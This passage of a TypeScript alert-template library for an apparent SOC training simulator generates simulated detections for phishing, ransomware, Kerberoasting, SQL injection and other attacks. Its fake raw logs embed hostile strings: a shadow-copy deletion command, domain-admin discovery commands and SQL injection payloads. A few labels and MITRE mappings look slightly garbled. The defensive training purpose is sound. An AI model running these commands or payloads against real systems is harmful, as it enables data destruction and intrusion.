// ============================================================
// SOC Simulator — alert template library
// 28 realistic detection scenarios across SIEM / EDR / NDR /
// WAF / Email GW / IAM / DLP / Cloud / K8s / SCA sensors,
// including FP + benign cases and multi-stage attack chains.
// Used by the detection engine (mini-services/soc-engine).
// ============================================================

import {
  type EngineAlert, type Severity, type ChainContext,
  rr, pick, hex, logTs, isoMinus, EXTERNAL_IPS, INTERNAL_IPS, HOSTNAMES, WORKSTATIONS,
  USERNAMES, MALICIOUS_DOMAINS, enrichmentFor, makeAlertId,
} from './ids'
import { buildEvidence, metaForKey } from './evidence'
import { productFor, riskScoreFor, entitiesForAlert, huntQueriesFor } from './siem'
import { levelsForKey } from './level-fit'

export type AlertContent = Omit<EngineAlert, 'id' | 'createdAt'>

export interface AlertTemplate {
  key: string
  type: string
  source: string
  severity: Severity
  weight: number
  gen: (ctx?: ChainContext) => AlertContent
}

const ext = (ctx?: ChainContext) => ctx?.extIP ?? pick(EXTERNAL_IPS)
const int = (ctx?: ChainContext) => ctx?.intIP ?? pick(INTERNAL_IPS)
const host = (ctx?: ChainContext) => ctx?.host ?? pick(HOSTNAMES)
const wkst = (ctx?: ChainContext) => ctx?.host ?? pick(WORKSTATIONS)
const user = (ctx?: ChainContext) => ctx?.user ?? pick(USERNAMES)
const dom = (ctx?: ChainContext) => ctx?.domain ?? pick(MALICIOUS_DOMAINS)
const eport = () => rr(40000, 65000)

// ============================================================
// TRUE POSITIVE — ATTACK DETECTIONS
// ============================================================
const ATTACK_TEMPLATES: AlertTemplate[] = [
  {
    key: 'ssh-bruteforce', type: 'Brute Force', source: 'SIEM', severity: 'High', weight: 10,
    gen: (ctx) => ({
      type: 'Brute Force', source: 'SIEM', severity: 'High',
      title: 'Multiple failed SSH logins from external IP',
      description: `${rr(35, 240)} failed SSH authentication attempts against ${host(ctx)} from a single external IP within ${rr(4, 25)} minutes. Attempted usernames include both valid and non-existent accounts, consistent with an automated brute-force tool.`,
      srcIP: ext(ctx), dstIP: int(ctx), srcPort: eport(), dstPort: 22, protocol: 'TCP',
      hostname: host(ctx), username: user(ctx),
      rawLog: `${logTs(30)} sshd[${rr(1000, 9999)}]: Failed password for invalid user ${user(ctx)} from ${ext(ctx)} port ${eport()} ssh2\n${logTs(20)} sshd[${rr(1000, 9999)}]: Failed password for ${user(ctx)} from ${ext(ctx)} port ${eport()} ssh2\n... (${rr(35, 240)} similar events, threshold=30/10m)`,
      mitreId: 'T1110.001', mitreName: 'Brute Force: Password Guessing', mitreTactic: 'Credential Access',
      groundTruth: 'True Positive',
      triageGuide: 'Is the source IP external? Do the attempted usernames match real accounts? Were there any SUCCESSFUL logins from this IP afterwards? Check threat intel for the source IP.',
      why: 'High-volume failed authentications from an external IP against valid account names is automated credential guessing. Even without a successful login it must be blocked and monitored — the same IP frequently returns with refined wordlists.',
      actions: ['Block source IP at perimeter firewall', 'Search auth logs for any SUCCESS from this IP', 'Verify MFA is enforced on targeted accounts', 'Add source IP to SIEM watchlist for 30 days'],
      enrichment: enrichmentFor('malicious'),
    }),
  },
  {
    key: 'password-spray', type: 'Password Spraying', source: 'IAM', severity: 'High', weight: 7,
    gen: (ctx) => ({
      type: 'Password Spraying', source: 'IAM', severity: 'High',
      title: 'One password tried against many accounts (password spray)',
      description: `Identity provider flagged ${rr(40, 180)} authentication attempts using the SAME password across ${rr(15, 60)} different accounts from one source. Each account received only 1-2 attempts — a classic password-spray pattern designed to evade lockout thresholds.`,
      srcIP: ext(ctx), dstIP: int(ctx), srcPort: eport(), dstPort: 443, protocol: 'HTTPS',
      hostname: 'dc-01', username: `${rr(15, 60)} accounts`,
      rawLog: `{"ts":"${logTs(10)}","event":"auth_failed","src":"${ext(ctx)}","tenant":"corp","attempts":${rr(40, 180)},"distinct_users":${rr(15, 60)},"per_user_attempts":1,"password_hash_match":"same_across_attempts","policy":"spray_detection"}`,
      mitreId: 'T1110.003', mitreName: 'Brute Force: Password Spraying', mitreTactic: 'Credential Access',
      groundTruth: 'True Positive',
      triageGuide: 'Password spraying = many accounts, FEW attempts each (opposite of brute force). Check if ANY of the accounts authenticated successfully. Identify which accounts exist vs. not.',
      why: 'The same credential tested against dozens of distinct accounts with per-account attempt counts below lockout thresholds is a password spray. This is one of the most common initial-access techniques against cloud identities.',
      actions: ['Force password reset on all targeted accounts', 'Check for successful auth from the source IP', 'Block source IP at WAF / identity provider', 'Review sign-in risk policies and MFA coverage'],
      enrichment: enrichmentFor('malicious'),
    }),
  },
  {
    key: 'phishing-attachment', type: 'Phishing', source: 'Email Gateway', severity: 'High', weight: 9,
    gen: (ctx) => {
      const recipientCount = rr(3, 18) // single source of truth: description + raw log must agree
      return {
      type: 'Phishing', source: 'Email Gateway', severity: 'High',
      title: 'Phishing email with macro attachment delivered to users',
      description: `Email gateway sandbox detonated a macro-enabled attachment impersonating the IT helpdesk. The document downloads a second-stage payload from an external host. Delivered to ${recipientCount} recipients before detection — the full mailbox purge list is in the Email evidence tab.`,
      srcIP: ext(ctx), dstIP: '10.0.1.5', srcPort: 587, dstPort: 25, protocol: 'SMTP',
      hostname: 'mail-gateway', username: user(ctx),
      rawLog: `ts=${logTs(8)} from="IT-Helpdesk <it-helpdesk@${dom(ctx)}>" recipients=${recipientCount} subject="Urgent: Password reset required within 24h" attachment="PasswordReset.docm" sha256=${hex(64)} sandbox_verdict="macro_downloads_payload" c2_url="hxxp://${dom(ctx)}/gate.php" delivery_status="delivered"`,
      mitreId: 'T1566.001', mitreName: 'Phishing: Spearphishing Attachment', mitreTactic: 'Initial Access',
      groundTruth: 'True Positive',
      triageGuide: 'This is a confirmed malicious email (sandbox verdict). Speed matters: find out whether any recipient OPENED the attachment, then hunt the payload on endpoints. Purge remaining copies from mailboxes.',
      why: 'The sandbox detonation is definitive — the macro fetches a remote payload. A phishing email that reached user inboxes is a live initial-access attempt; every minute increases the chance a user opens it.',
      actions: ['Purge all copies from every mailbox (gateway search & destroy)', 'Identify recipients and check endpoint telemetry for the attachment hash', 'Block sender domain + payload URL at gateway/proxy', 'Reset credentials for any user who opened the attachment'],
      enrichment: enrichmentFor('phishing'),
      }
    },
  },
  {
    key: 'phishing-url-click', type: 'Phishing', source: 'Web Proxy', severity: 'Medium', weight: 7,
    gen: (ctx) => ({
      type: 'Phishing', source: 'Web Proxy', severity: 'Medium',
      title: 'User clicked credential-phishing link',
      description: `Web proxy logs show ${user(ctx)} on ${wkst(ctx)} navigated to a look-alike Microsoft login page at ${dom(ctx)} and submitted the form. The domain was registered ${rr(3, 30)} days ago and is flagged by two intel feeds.`,
      srcIP: int(ctx), dstIP: ext(ctx), srcPort: eport(), dstPort: 443, protocol: 'HTTPS',
      hostname: wkst(ctx), username: user(ctx),
      rawLog: `${logTs(6)} PROXY user=${user(ctx)} host=${wkst(ctx)} method=POST url="https://${dom(ctx)}/login" category="credential_theft" submitted_fields=["email","password"] bytes_in=${rr(400, 900)} bytes_out=${rr(1200, 2600)} verdict="phish" intel="PhishTank,OpenPhish"`,
      mitreId: 'T1566.002', mitreName: 'Phishing: Spearphishing Link', mitreTactic: 'Initial Access',
      groundTruth: 'True Positive',
      triageGuide: 'A form POST to a phishing domain means credentials were very likely harvested. Treat the account as compromised until proven otherwise: reset password, revoke sessions/tokens, review recent activity of that account.',
      why: 'The user did not merely receive a phish — proxy telemetry shows they submitted credentials to a known look-alike domain. Assume the credentials are now in attacker hands; the account needs immediate containment.',
      actions: ['Force password reset + revoke all active sessions for the user', 'Review sign-in logs for the account (new locations/IMAP)', 'Block the domain at proxy and DNS resolver', 'Check whether the user downloaded any files from the domain'],
      enrichment: enrichmentFor('phishing'),
    }),
  },
  {
    key: 'malware-dropper', type: 'Malware', source: 'EDR', severity: 'Critical', weight: 8,
    gen: (ctx) => ({
      type: 'Malware', source: 'EDR', severity: 'Critical',
      title: 'Trojan dropper executed on endpoint',
      description: `EDR behavioral engine detected a suspicious binary executing from a user-writable path on ${wkst(ctx)}. The process injected into explorer.exe, established an outbound connection, and attempted to persist via a Run registry key.`,
      srcIP: int(ctx), dstIP: ext(ctx), srcPort: eport(), dstPort: 443, protocol: 'TCP',
      hostname: wkst(ctx), username: user(ctx),
      rawLog: `{"ts":"${logTs(4)}","host":"${wkst(ctx)}","proc":"update.exe","pid":${rr(1000, 9999)},"parent":"winword.exe","path":"C:\\\\Users\\\\${user(ctx)}\\\\AppData\\\\Local\\\\Temp\\\\","sha256":"${ctx?.dropperSha ?? hex(64)}","detection":"Trojan.Emotet.Dropper","behaviors":["process_injection:explorer.exe","run_key_persist","https_beacon:${ext(ctx)}"],"action":"detected"}`,
      mitreId: 'T1059.001', mitreName: 'Command & Scripting Interpreter: PowerShell', mitreTactic: 'Execution',
      groundTruth: 'True Positive',
      triageGuide: 'Parent process is an Office app — this is a document-triggered execution. Isolate the host NOW, preserve evidence, then hunt for lateral movement. Do NOT just delete the file.',
      why: 'Office parent process + execution from Temp + injection + persistence + outbound beacon is a textbook dropper. This endpoint must be treated as fully compromised and isolated for forensics.',
      actions: ['Network-isolate the endpoint via EDR (do not power off)', 'Capture memory + triage package for forensics', 'Block C2 IP and file hash across the estate', 'Hunt the hash on all endpoints', 'Reset credentials of the logged-on user'],
      enrichment: enrichmentFor('malicious'),
    }),
  },
  {
    key: 'c2-beacon', type: 'C2 Communication', source: 'NDR', severity: 'Critical', weight: 8,
    gen: (ctx) => ({
      type: 'C2 Communication', source: 'NDR', severity: 'Critical',
      title: 'Periodic C2 beaconing consistent with Cobalt Strike',
      description: `Network detection analytics found ${wkst(ctx)} contacting ${ext(ctx)} every 60s (±20% jitter) for the last ${ctx?.stageEventTs ? Math.max(2, Math.round((Date.now() - Date.parse(ctx.stageEventTs)) / 60000)) : rr(30, 180)} minutes. TLS fingerprint (JA3) and URI structure match known Cobalt Strike Malleable C2 profiles.`,
      srcIP: int(ctx), dstIP: ext(ctx), srcPort: eport(), dstPort: 443, protocol: 'HTTPS',
      hostname: wkst(ctx), username: user(ctx),
      rawLog: `{"ts":"${logTs(1)}","src":"${int(ctx)}","dst":"${ext(ctx)}:443","proto":"tcp","interval_s":60,"jitter":0.2,"bytes_out":${rr(28000, 38000)},"bytes_in":${rr(300, 800)},"ja3":"72a589da0cb4c6c08c6b","uri":"/api/v1/health","ssl_cn":"${dom(ctx)}","verdict":"cobalt_strike_malleable_c2","conf":${rr(90, 99)}}`,
      mitreId: 'T1071.001', mitreName: 'Application Layer Protocol: Web Protocols', mitreTactic: 'Command and Control',
      groundTruth: 'True Positive',
      triageGuide: 'Regular interval + jitter + small request/large response asymmetry = beacon. Check how long it has been going (dwell time), then isolate the host and preserve the PCAP before blocking (so you keep evidence).',
      why: 'Machine-timed callbacks with jitter, consistent payload sizes and a JA3 matching known C2 tooling mean an implant is running on this host. The host is compromised — this becomes an incident.',
      actions: ['Isolate the host immediately (EDR containment)', 'Capture PCAP of the C2 session BEFORE blocking the IP', 'Block C2 domain/IP at firewall, proxy and DNS', 'Open a Severity-1 incident and check for lateral movement', 'Hunt the JA3 hash across the network'],
      enrichment: enrichmentFor('c2'),
    }),
  },
  {
    key: 'dns-tunneling', type: 'DNS Tunneling', source: 'DNS Security', severity: 'Medium', weight: 6,
    gen: (ctx) => ({
      type: 'DNS Tunneling', source: 'DNS Security', severity: 'Medium',
      title: 'DNS tunneling / exfil channel suspected',
      description: `Recursive resolver analytics flagged ${rr(60, 300)} TXT queries from ${wkst(ctx)} toward ${dom(ctx)} with high-entropy subdomains up to 63 chars. Response sizes are near the 255-byte TXT limit — consistent with DNS tunneling used for C2 or data theft.`,
      srcIP: int(ctx), dstIP: '10.0.1.1', srcPort: eport(), dstPort: 53, protocol: 'UDP',
      hostname: wkst(ctx), username: user(ctx),
      rawLog: `${logTs(3)} dns_query src=${int(ctx)} qname="${hex(18)}.${hex(8)}.${dom(ctx)}" qtype=TXT resp_len=${rr(220, 255)} entropy=4.7 qpm=${rr(60, 300)} unique_subdomains=${rr(200, 900)} verdict="tunneling_suspected"`,
      mitreId: 'T1071.004', mitreName: 'Application Layer Protocol: DNS', mitreTactic: 'Command and Control',
      groundTruth: 'True Positive',
      triageGuide: 'Long high-entropy subdomains + TXT records + high query rate is encoded data inside DNS. Identify the process making the queries and whether confidential data could be encoded in them.',
      why: 'Legitimate software does not generate hundreds of random 63-character TXT subdomains. This is a covert DNS channel — commonly used to bypass egress filtering because DNS is almost always allowed out.',
      actions: ['Sinkhole the domain at the resolver', 'Identify the process on the host issuing queries', 'Estimate exfiltrated volume (query count × payload size)', 'Full AV/EDR scan of the host', 'Consider restricting TXT lookups for external domains'],
      enrichment: enrichmentFor('malicious'),
    }),
  },
  {
    key: 'ransomware', type: 'Ransomware', source: 'EDR', severity: 'Critical', weight: 4,
    gen: (ctx) => ({
      type: 'Ransomware', source: 'EDR', severity: 'Critical',
      title: 'ACTIVE RANSOMWARE — mass file encryption detected',
      description: `EDR detected mass file modification on ${host(ctx)}: ${rr(500, 8000)} files renamed with .locked extension in ${rr(60, 400)} seconds, shadow copies deleted (vssadmin), and a ransom note (READ_ME.txt) dropped in multiple shares. Encryption is still in progress.`,
      srcIP: int(ctx), dstIP: int(ctx), srcPort: null, dstPort: 445, protocol: 'SMB',
      hostname: host(ctx), username: user(ctx),
      rawLog: `{"ts":"${logTs(0)}","host":"${host(ctx)}","event":"mass_file_encryption","files_affected":${rr(500, 8000)},"new_extension":".locked","note":"READ_ME.txt","vss_delete":"vssadmin delete shadows /all /quiet","proc":"vssadmin.exe→${hex(8)}.exe","shares_touched":["\\\\file-server-01\\public","\\\\file-server-01\\finance"],"crypto_wallet":"bc1q${hex(20)}","status":"IN_PROGRESS"}`,
      mitreId: 'T1486', mitreName: 'Data Encrypted for Impact', mitreTactic: 'Impact',
      groundTruth: 'True Positive',
      triageGuide: 'SEV-1. Isolate the host but DO NOT power off (memory forensics). Kill the encryption process via EDR. Protect backups IMMEDIATELY — ransomware hunts for them next. Notify IR lead + management.',
      why: 'Mass renaming + shadow-copy deletion + ransom notes + SMB share encryption is active ransomware, not a detection anomaly. Minutes matter: every minute of continued execution encrypts more data.',
      actions: ['SEV-1: activate incident response + management notification', 'Isolate host(s) via EDR — do NOT power off', 'Kill the encryption process tree via EDR remote action', 'Take backup systems offline / verify backup integrity', 'Identify patient zero and the initial access vector', 'Preserve ransom note + samples for negotiator/forensics'],
      enrichment: enrichmentFor('clean'),
    }),
  },
  {
    key: 'lateral-wmi', type: 'Lateral Movement', source: 'SIEM', severity: 'High', weight: 6,
    gen: (ctx) => ({
      type: 'Lateral Movement', source: 'SIEM', severity: 'High',
      title: 'Suspicious remote WMI execution to server',
      description: `WMI event-subscription execution detected from ${wkst(ctx)} targeting ${host(ctx)} — a workstation initiating management traffic to a production server. The source host has no change ticket and does not belong to any admin jump-host group.`,
      srcIP: int(ctx), dstIP: int(ctx), srcPort: eport(), dstPort: 135, protocol: 'TCP',
      hostname: host(ctx), username: user(ctx),
      rawLog: `${logTs(5)} WMI src=${int(ctx)} dst=${int(ctx)}:135 user=${user(ctx)} method="Win32_Process.Create" cmdline="cmd.exe /c whoami && net group \\"Domain Admins\\" /domain" lateral=true src_asset_class=workstation dst_asset_class=server ticket=none`,
      mitreId: 'T1047', mitreName: 'Windows Management Instrumentation', mitreTactic: 'Execution',
      groundTruth: 'True Positive',
      triageGuide: 'Workstation→server WMI with discovery commands (whoami, net group) is attacker reconnaissance. Check whether the SOURCE workstation is compromised — this alert is usually the second act, not the first.',
      why: 'The command line performs privilege discovery (net group Domain Admins) over covert remote execution from a non-admin asset with no change ticket. This is an intruder enumerating the domain from a foothold.',
      actions: ['Investigate and isolate the SOURCE workstation', 'Review all WMI/WinRM activity from that source', 'Check destination host for new accounts/scheduled tasks', 'Search authentication logs for the involved account', 'Escalate — lateral movement means the perimeter was already breached'],
      enrichment: enrichmentFor('clean'),
    }),
  },
  {
    key: 'lateral-psexec', type: 'Lateral Movement', source: 'EDR', severity: 'High', weight: 5,
    gen: (ctx) => ({
      type: 'Lateral Movement', source: 'EDR', severity: 'High',
      title: 'PsExec-style remote service installation',
      description: `A remote service named PSEXESVC was installed on ${host(ctx)} by ${user(ctx)} from ${int(ctx)}, followed by execution of an unsigned binary from an ADMIN$ share drop.`,
      srcIP: int(ctx), dstIP: int(ctx), srcPort: eport(), dstPort: 445, protocol: 'SMB',
      hostname: host(ctx), username: user(ctx),
      rawLog: `{"ts":"${logTs(3)}","host":"${host(ctx)}","event":"service_install","service":"PSEXESVC","installed_by":"${user(ctx)}","remote_src":"${int(ctx)}","image":"\\\\\\\\${int(ctx)}\\\\ADMIN$\\\\${hex(6)}.exe","signed":false,"cmdline":"${hex(6)}.exe -i","logon_type":3}`,
      mitreId: 'T1021.002', mitreName: 'Remote Services: SMB/Windows Admin Shares', mitreTactic: 'Lateral Movement',
      groundTruth: 'True Positive',
      triageGuide: 'Admin-share binary drop + remote service creation is PsExec-style tooling (used by admins AND attackers). Distinguish by context: asset classes, ticket, timing, and what the dropped binary does next.',
      why: 'An unsigned executable dropped via ADMIN$ and launched as a service from a non-jump-host machine, with no change record, matches attacker lateral movement tooling far more than standard admin practice.',
      actions: ['Quarantine the dropped binary (hash it first)', 'Pull the source host into investigation', 'Check scheduled tasks / services / run keys on destination', 'Map the full SMB session history between the two hosts', 'Escalate to Tier 2 with both hostnames'],
      enrichment: enrichmentFor('clean'),
    }),
  },
  {
    key: 'impossible-travel', type: 'Account Compromise', source: 'IAM', severity: 'Critical', weight: 7,
    gen: (ctx) => {
      // data quality: ONE source of truth for geo + gap so description, raw log and enrichment agree
      const geo = pick(['Moscow, RU', 'Lagos, NG', 'Hanoi, VN'])
      const gapMin = 10 // prior sign-in is logTs(600) → exactly 10 minutes
      const extIp = ext(ctx)
      return {
      type: 'Account Compromise', source: 'IAM', severity: 'Critical',
      title: 'Impossible travel — privileged account used from two countries',
      description: `Privileged account ${user(ctx)} authenticated successfully from ${geo} ${gapMin} minutes after a successful sign-in from the corporate office (Ashburn, US). Both sessions are currently ACTIVE. The new location has no prior history for this account.`,
      srcIP: extIp, dstIP: int(ctx), srcPort: eport(), dstPort: 443, protocol: 'HTTPS',
      hostname: 'azure-ad / SSO', username: user(ctx),
      rawLog: `{"ts":"${logTs(2)}","event":"sign_in_success","user":"${user(ctx)}","src":"${extIp}","geo":"${geo}","device":"unknown","mfa":"satisfied_by_claim","risk":"high","prior_sign_in":{"ts":"${logTs(600)}","geo":"Ashburn US (HQ)","device":"corp-laptop"},"sessions_active":2,"impossible_travel":true,"travel_minutes":${gapMin}}`,
      mitreId: 'T1078', mitreName: 'Valid Accounts', mitreTactic: 'Defense Evasion',
      groundTruth: 'True Positive',
      triageGuide: 'Two active sessions from mutually distant geographies is physically impossible — one is the attacker. Treat the account as compromised: revoke sessions FIRST, then reset, then review what the foreign session did.',
      why: 'The MFA "satisfied_by_claim" flag plus an unseen device in a new country means the attacker likely used a stolen session token (AiTM phishing), bypassing the password AND the second factor. Only full session revocation cuts them off.',
      actions: ['Revoke ALL sessions/tokens for the account immediately', 'Force password reset + re-register MFA', 'Audit mailbox rules & OAuth grants created by the foreign session', 'Identify the AiTM phishing entry point', 'Check for other accounts with the same pattern'],
      enrichment: enrichmentFor('malicious', { srcGeo: geo }), // enrichment geo = event geo (no contradiction)
      }
    },
  },
  {
    key: 'kerberoasting', type: 'Credential Access', source: 'SIEM', severity: 'High', weight: 5,
    gen: (ctx) => ({
      type: 'Credential Access', source: 'SIEM', severity: 'High',
      title: 'Kerberoasting — bulk service ticket requests',
      description: `Account ${user(ctx)} requested TGS tickets for ${rr(12, 60)} SPNs within ${rr(1, 4)} minutes, including high-value SQL and backup service accounts. RC4 (weak) encryption was requested for all tickets — offline cracking preparation.`,
      srcIP: int(ctx), dstIP: '10.0.1.10', srcPort: eport(), dstPort: 88, protocol: 'TCP',
      hostname: 'dc-01', username: user(ctx),
      rawLog: `${logTs(4)} KERBEROS src=${int(ctx)} user=${user(ctx)} etype=RC4-HMAC spn_count=${rr(12, 60)} window="${rr(1, 4)}m" notable_spns=["MSSQLSvc/sql-prod-01","MSSQLSvc/sql-prod-02","backup/srv-backup"] request_rate=abnormal event=4769`,
      mitreId: 'T1558.003', mitreName: 'Steal or Forge Kerberos Tickets: Kerberoasting', mitreTactic: 'Credential Access',
      groundTruth: 'True Positive',
      triageGuide: 'Any user can request service tickets — the abuse signal is BULK requests with RC4 from a non-service host. Find the tool on the source host, then check whether the targeted service accounts have long, crackable passwords.',
      why: 'Requesting many RC4-encrypted service tickets from a workstation (where Rubeus/Impacket run) indicates offline password cracking prep. Compromised service accounts often have 90+ day passwords that crack in hours.',
      actions: ['Investigate the source host for Rubeus/Impacket artifacts', 'Rotate passwords of targeted service accounts (25+ chars)', 'Audit the involved account\'s group memberships', 'Consider AES-only Kerberos policy', 'Check domain logs for subsequent ticket usage'],
      enrichment: enrichmentFor('clean'),
    }),
  },
  {
    key: 'data-exfil', type: 'Data Exfiltration', source: 'DLP', severity: 'Critical', weight: 6,
    gen: (ctx) => ({
      type: 'Data Exfiltration', source: 'DLP', severity: 'Critical',
      title: 'Bulk sensitive data transfer to external storage',
      description: `DLP detected ${rr(2, 12)} GB leaving ${host(ctx)} toward ${dom(ctx)} (external cloud storage). Files match the "Customer PII" and "Financial" classifiers. Transfer occurred outside business hours and is ${rr(20, 90)}x the host's 30-day baseline.`,
      srcIP: int(ctx), dstIP: ext(ctx), srcPort: eport(), dstPort: 443, protocol: 'HTTPS',
      hostname: host(ctx), username: user(ctx),
      rawLog: `{"ts":"${logTs(15)}","src_host":"${host(ctx)}","user":"${user(ctx)}","dst":"${dom(ctx)} [${ext(ctx)}]","bytes":${rr(2000000000, 12000000000)},"files":${rr(80, 700)},"dlp_classifiers":["Customer_PII","PCI_Financial"],"baseline_multiple":${rr(20, 90)},"after_hours":true,"protocol":"HTTPS"}`,
      mitreId: 'T1048', mitreName: 'Exfiltration Over Alternative Protocol', mitreTactic: 'Exfiltration',
      groundTruth: 'True Positive',
      triageGuide: 'Confirm with the data owner whether an authorized transfer exists (no ticket = escalate). Then: who/what process moved the files, exactly which classifiers, and has the destination been seen before? Legal/DPO may need notification.',
      why: 'Classified PII leaving to personal cloud storage after hours at 20-90x baseline has no legitimate explanation without a change/transfer ticket. This is either data theft or a severely misconfigured sync — both are reportable events.',
      actions: ['Block the destination domain/IP', 'Identify the process or sync client responsible', 'Inventory exactly which records left (breach assessment)', 'Notify DPO/legal for regulatory assessment (GDPR 72h clock)', 'Preserve logs + endpoint evidence', 'Open a SEV-1/SEV-2 incident'],
      enrichment: enrichmentFor('malicious'),
    }),
  },
  {
    key: 'sqli', type: 'Web Attack', source: 'WAF', severity: 'High', weight: 6,
    gen: (ctx) => ({
      type: 'Web Attack', source: 'WAF', severity: 'High',
      title: 'SQL injection attempts against customer portal',
      description: `WAF blocked ${rr(30, 400)} requests containing SQL injection payloads targeting /api/login and /api/search on ${host(ctx)}. Payloads progress from simple OR-1=1 tautologies to time-based blind injection — an active, learning attacker.`,
      srcIP: ext(ctx), dstIP: int(ctx), srcPort: eport(), dstPort: 443, protocol: 'HTTPS',
      hostname: host(ctx), username: 'anonymous',
      rawLog: `ts=${logTs(2)} waf=BLOCK src=${ext(ctx)} req="POST /api/login" body="email=admin'--&pass=x" rule=942100 sqli_score=${rr(40, 95)} | ts=${logTs(1)} waf=BLOCK src=${ext(ctx)} req="GET /api/search?q=1%27%20AND%20SLEEP(5)--%20" rule=942130`,
      mitreId: 'T1190', mitreName: 'Exploit Public-Facing Application', mitreTactic: 'Initial Access',
      groundTruth: 'True Positive',
      triageGuide: 'WAF blocked the requests — but check for BYPASSES: any 2xx responses to similar payloads (encoding tricks)? Correlate app-layer logs for slow queries (blind SQLi timing). Assume the attacker will keep probing.',
      why: 'Escalating payload sophistication shows a human-directed attack, not a scanner. Even when blocked, this proves someone is actively hunting an injection path into the application — worth tracking and hardening.',
      actions: ['Verify no WAF bypasses produced 2xx responses', 'Check DB slow-query logs for SLEEP/BENCHMARK artifacts', 'Add source IP to blocklist + rate-limit the endpoints', 'Notify AppSec for parameterized-query review', 'Create a watchlist for the source IP'],
      enrichment: enrichmentFor('scanner'),
    }),
  },
  {
    key: 'port-scan', type: 'Reconnaissance', source: 'IDS/IPS', severity: 'Medium', weight: 8,
    gen: (ctx) => ({
      type: 'Reconnaissance', source: 'IDS/IPS', severity: 'Medium',
      title: 'External port scan against internet-facing range',
      description: `IDS flagged a SYN scan from ${ext(ctx)} touching ${rr(3, 20)} hosts and ${rr(200, 2000)} ports in 5 minutes — sequential port order, no full connections completed. Classic pre-attack reconnaissance.`,
      srcIP: ext(ctx), dstIP: int(ctx), srcPort: eport(), dstPort: 0, protocol: 'TCP',
      hostname: 'perimeter', username: 'N/A',
      rawLog: `${logTs(4)} [**] [1:2010937:3] ET SCAN Suspicious inbound to Nmap [**] ${ext(ctx)} -> ${int(ctx)} | ports=${rr(200, 2000)} hosts=${rr(3, 20)} scan_type=SYN half_open=true duration=5m syn_rate=${rr(50, 400)}/s`,
      mitreId: 'T1046', mitreName: 'Network Service Discovery', mitreTactic: 'Discovery',
      groundTruth: 'True Positive',
      triageGuide: 'Recon alone rarely harms — the risk is what FOLLOWS it. Was this IP seen attacking later (exploit attempts, brute force)? Block it, and use the scanned port list to verify your exposed surface.',
      why: 'Sequential half-open scanning is hostile mapping of your perimeter. While low-impact itself, it is the standard precursor to targeted exploitation and must be blocked and correlated.',
      actions: ['Block source IP at edge firewall', 'Correlate: any alerts from this IP in the next 24h?', 'Verify scanned ports match intended exposure', 'Feed the IP into the watchlist', 'Document for trend reporting'],
      enrichment: enrichmentFor('scanner'),
    }),
  },
  {
    key: 'ddos', type: 'DDoS', source: 'NDR', severity: 'Critical', weight: 4,
    gen: (ctx) => ({
      type: 'DDoS', source: 'NDR', severity: 'Critical',
      title: 'Volumetric DDoS against web tier',
      description: `Inbound traffic to ${host(ctx)} jumped ${rr(15, 80)}x baseline to ${rr(6, 60)} Gbps from ${rr(800, 12000)} unique sources (botnet signature). SYN + HTTP GET flood mix. Edge links at ${rr(80, 95)}% saturation — customer impact beginning.`,
      srcIP: ext(ctx), dstIP: int(ctx), srcPort: eport(), dstPort: 443, protocol: 'TCP/UDP',
      hostname: host(ctx), username: 'N/A',
      rawLog: `{"ts":"${logTs(0)}","target":"${int(ctx)}:443","pps":${rr(800000, 9000000)},"bps":"${rr(6, 60)}G","sources":${rr(800, 12000)},"vectors":["SYN flood","HTTP GET /?${hex(8)}"],"link_sat":0.${rr(80, 95)},"origin_health":"degraded","mitigation":"standby"}`,
      mitreId: 'T1498', mitreName: 'Network Denial of Service', mitreTactic: 'Impact',
      groundTruth: 'True Positive',
      triageGuide: 'This is availability-impacting NOW. Engage the DDoS scrubbing provider / upstream ISP, apply rate-limits, and start the incident comms bridge. Track: vectors, volume, source geography.',
      why: 'Thousands of coordinated sources saturating links with SYN+GET floods is a botnet volumetric attack. No patch or block-list fixes this at host level — upstream scrubbing is the only effective response.',
      actions: ['Activate DDoS mitigation / scrubbing (provider on-call)', 'Contact upstream ISP for traffic shaping', 'Apply edge rate-limits and SYN cookies', 'Verify origin health, spin up capacity if possible', 'Open incident + stakeholder comms bridge'],
      enrichment: enrichmentFor('clean'),
    }),
  },
  {
    key: 'cloud-key', type: 'Cloud Compromise', source: 'CloudTrail', severity: 'High', weight: 5,
    gen: (ctx) => ({
      type: 'Cloud Compromise', source: 'CloudTrail', severity: 'High',
      title: 'Exposed AWS key used from unfamiliar region',
      description: `Access key AKIA…${hex(4).toUpperCase()} belonging to the CI/CD role was used from an ASV region never used before. API calls include iam:ListUsers, sts:GetCallerIdentity and an attempted s3:CreateBucket named "${hex(8)}-backup".`,
      srcIP: ext(ctx), dstIP: 'aws-api', srcPort: eport(), dstPort: 443, protocol: 'HTTPS',
      hostname: 'aws-account-7219', username: 'ci-deploy-role',
      rawLog: `{"event":"CreateBucket","user":"A ROCAI${hex(4).toUpperCase()}","src_ip":"${ext(ctx)}","region":"${pick(['ap-southeast-1', 'sa-east-1', 'eu-north-1'])}","mfa":false,"new_region":true,"prior_calls":["ListUsers","GetCallerIdentity"],"tls_fp":"python-botocore","alert":"exposed_key_usage"}`,
      mitreId: 'T1552.007', mitreName: 'Unsecured Credentials: Container API', mitreTactic: 'Credential Access',
      groundTruth: 'True Positive',
      triageGuide: 'CI keys should only ever come from the runner subnet. A new region + discovery calls (ListUsers) + python-botocore UA = key found on a public repo or in a leaked image. Rotate the key, then audit every action it performed.',
      why: 'The key belongs to CI/CD but is used from an external IP in a never-used region with enumeration API calls — the signature of a key leaked to GitHub/public registries being replayed by a scripted attacker.',
      actions: ['Deactivate + rotate the access key immediately', 'Review CloudTrail for ALL actions by this key', 'Check for created persistence (new IAM users/roles/keys)', 'Hunt for the leak source (public repos, images, logs)', 'Enforce IAM conditions: source IP + region allow-list'],
      enrichment: enrichmentFor('malicious'),
    }),
  },
  {
    key: 'container-escape', type: 'Container', source: 'K8s Audit', severity: 'Critical', weight: 4,
    gen: (ctx) => ({
      type: 'Container', source: 'K8s Audit', severity: 'Critical',
      title: 'Privileged container — host escape attempt',
      description: `Pod "${hex(6)}-debug" started on k8s-node-05 with privileged:true, hostPID:true and hostPath:/ mounted. Binary inside the pod touched /etc/shadow and read the node's container runtime socket — an in-progress container escape.`,
      srcIP: int(ctx), dstIP: int(ctx), srcPort: null, dstPort: 10250, protocol: 'HTTPS',
      hostname: 'k8s-node-05', username: 'system:serviceaccount:dev:deploy-bot',
